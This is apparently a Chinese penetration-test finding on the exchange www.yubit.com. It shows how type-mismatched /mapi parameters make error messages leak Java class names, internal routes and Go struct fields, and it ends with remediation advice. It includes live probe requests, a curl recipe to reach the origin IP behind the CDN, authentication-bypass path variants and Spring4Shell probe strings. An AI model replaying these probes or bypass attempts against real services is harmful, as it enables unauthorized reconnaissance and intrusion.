# 交易所 /mapi 参数类型错误回显后端实现细节

## 前置条件
- 一个普通登录用户即可（**私有端点**，需 `Cookie: auth_token=<token>`；`/private` 无 Cookie 一律 `{"code":26200007,"message":"auth verify fail"}`）。
- 目标在 EdgeOne 后，直连回源最稳：
  `curl --noproxy '*' --resolve www.yubit.com:443:<回源IP> -H 'Host: www.yubit.com' --http1.1 -H 'Connection: close'`
- 串行间隔 ≥2.5s；只发只读/零影响的请求，别对写接口做脏数据验证。

## 一、Java/Spring 侧：FQCN + NumberFormatException 原文
把「数值型」参数赋成非数字（最省事的 `null`）：
```http
GET /mapi/cht-asset-withdraw/private/v1/quick/ap/quoted/list?fiatAmount=null&fiatCurrency=USD&cryptoCurrency=USDT HTTP/1.1
Host: www.yubit.com
Cookie: auth_token=<token>
```
回显：
```json
{"code":10200000,"message":"Failed to convert property value of type 'java.lang.String' to required type 'java.math.BigDecimal' for property 'fiatAmount'; nested exception is java.lang.NumberFormatException: Character n is neither a decimal digit number, decimal point, nor \"e\" notation exponential mark."}
```
判据：message 中出现 `property value of type 'java.lang.String' to required type 'java.math.<Xxx>' for property '<字段名>'` ⇒ 后端用 Spring `WebDataBinder` 把 query 参数直接绑定到 POJO，**同时拿到字段名与字段类型**（可据此穷举字段语义）。

## 二、同一面的第二种泄露：strip `/mapi` 后的内部上游路由
把标量参数改成对象/数组形态（Spring 认 `fiatAmount[amount]=100`，传到下游序列化失败）：
```http
GET /mapi/cht-asset-withdraw/private/v1/quick/ap/get?fiatAmount%5Bx%5D=1&fiatCurrency%5Bx%5D=USD HTTP/1.1
Host: www.yubit.com
Cookie: auth_token=<token>
```
回显：
```json
{"code":10200000,"message":"status: 500; url: /cht-asset-withdraw/private/v1/quick/ap/get"}
```
判据：`message` 里出现 `status: 500; url: /<服务名>/private/v1/...` ⇒ 网关错误处理层把**去掉 `/mapi` 前缀的内部上游路由**回显出来，直接确认前缀剥离规则与后端服务命名（本例同时拿到 `.../quick/ap/quoted/list`、`.../quick/ap/get`、`.../white/address/modify`）。
注意：写接口（如 `white/address/modify` 传 `{"id":[...]}`）也会同样回显 500 url，但**不会落库**（实测零影响）；仍建议只打 GET/只读接口。

## 三、Go 侧：encoding/json 结构体名 + 字段类型
```http
POST /mapi/prediction/private/v1/order/create HTTP/1.1
Host: www.yubit.com
Cookie: auth_token=<token>
Content-Type: application/json

{"accountType":["SIM"],"side":"BUY","outcome":"YES","orderType":"LIMIT","qty":"10","price":"0.15","requestId":"zzq7979oc1"}
```
```json
{"code":36400001,"message":"json: cannot unmarshal array into Go struct field OrderCreateReq.accountType of type string"}
```
```http
POST /mapi/prediction/private/v1/order/cancel HTTP/1.1
Content-Type: application/json

{"accountType":"SIM","orderId":1,"requestId":"zzq7979c1"}
```
```json
{"code":36400001,"message":"json: cannot unmarshal number into Go struct field OrderCancelReq.orderId of type string"}
```
判据：`json: cannot unmarshal <类型> into Go struct field <Struct>.<Field> of type <type>` ⇒ 后端是 Go + `encoding/json`（非 DisallowUnknownFields），可一次性读出 DTO 名、字段名、字段类型（本例 `orderId` 只能传 string，传 number 必失败）。

## 四、判断边界（避免误升级）
- 只有 FQCN/路由/DTO 名：归 info-leak low，不可升级。
- 内部路由**不可**直接访问：`GET https://<host>/cht-asset-withdraw/private/v1/...` 返回 `307 Location: /en-US/...`，落到前端 catch-all，到不了后端。
- `/private` 鉴权绕过矩阵全阴性（无 Cookie 均被拦）：`/Private/`、`/PRIVATE/` → 404；`/%70rivate/`、`/p%72ivate/`、`/private%2Fv1/`、`/./private/`、`//private/`、`/mapi//...`、`/quick/ap/./quoted/list` → 26200007；`/quoted/list;x=1` → 404。
- 网关路由头不采信：`X-Original-URL` / `X-Rewrite-URL` / `X-Forwarded-Uri` 指向内部 private 路由，仍 26200007。
- Spring 数据绑定报错**不等于** Spring4Shell：`?class=1` 被静默忽略（业务 200/code:0），`?class.module=1` 与完整 `classLoader.pipeline.first.*` 全部被 EdgeOne 566 拦截；无 Tomcat/JSP 证据。详见同目标 negative 条目「Spring WebDataBinder 类型转换报错回显 ≠ Spring4Shell 可利用」。

## 五、失败/误判的常见原因
- 不带 Cookie 去打：只会拿到 26200007，误判接口不存在。
- 走平台 mitm 代理而未 `--noproxy`：回包可能被中间层改写成统一错误页 ⇒ 假阴性。
- 用极小间隔连发：EdgeOne 侧可能 400 空体/限流，换回源 IP + `Connection: close` + 串行 ≥2.5s。
- 8KB 级超长 query 在边缘直接 400 空体，别当成后端过滤。

## 六、修复建议
网关/应用统一异常兜底：对外只返回通用业务码，不回 `java.math.BigDecimal` 等 FQCN、`NumberFormatException` 原文、内部上游路由与 Go `encoding/json` 结构体字段信息；在应用层收口异常响应脱敏（当前仅靠 EdgeOne 兜 Spring4Shell，属被动防御）。